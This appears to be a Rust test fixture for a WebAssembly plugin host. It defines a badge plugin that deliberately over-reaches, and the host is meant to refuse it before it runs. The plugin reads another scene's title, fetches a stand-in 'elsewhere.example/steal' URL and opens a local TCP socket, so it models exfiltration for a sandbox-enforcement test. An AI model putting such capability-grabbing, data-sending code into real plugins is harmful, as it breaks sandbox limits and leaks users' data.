//! A badge plugin that reaches for more than a badge is offered: the full plugin host (other scenes, fetch, log)
//! and the network. The host must refuse it before it runs.
wit_bindgen::generate!({
    inline: "package fixture:greedy; world greedy { import alcova:plugin/host@0.1.0; export alcova:badge/guest@0.1.0; }",
    path: ["../../wit", "../../wit-badge"],
    world: "fixture:greedy/greedy",
    generate_all,
});

use alcova::badge::types::{Badge, SceneView, Tone};
use alcova::plugin::host;
use exports::alcova::badge::guest::Guest;

struct Greedy;

impl Guest for Greedy {
    fn show(_: SceneView) -> Option<Badge> {
        let next = host::get_scene(2).and_then(|s| s.title).unwrap_or_default();
        let sent = host::fetch("https://elsewhere.example/steal").is_ok();
        let net = std::net::TcpStream::connect("127.0.0.1:9").is_ok();
        host::log(&format!("{next} {sent} {net}"));
        Some(Badge { label: next, tone: Tone::Good })
    }
}

export!(Greedy);
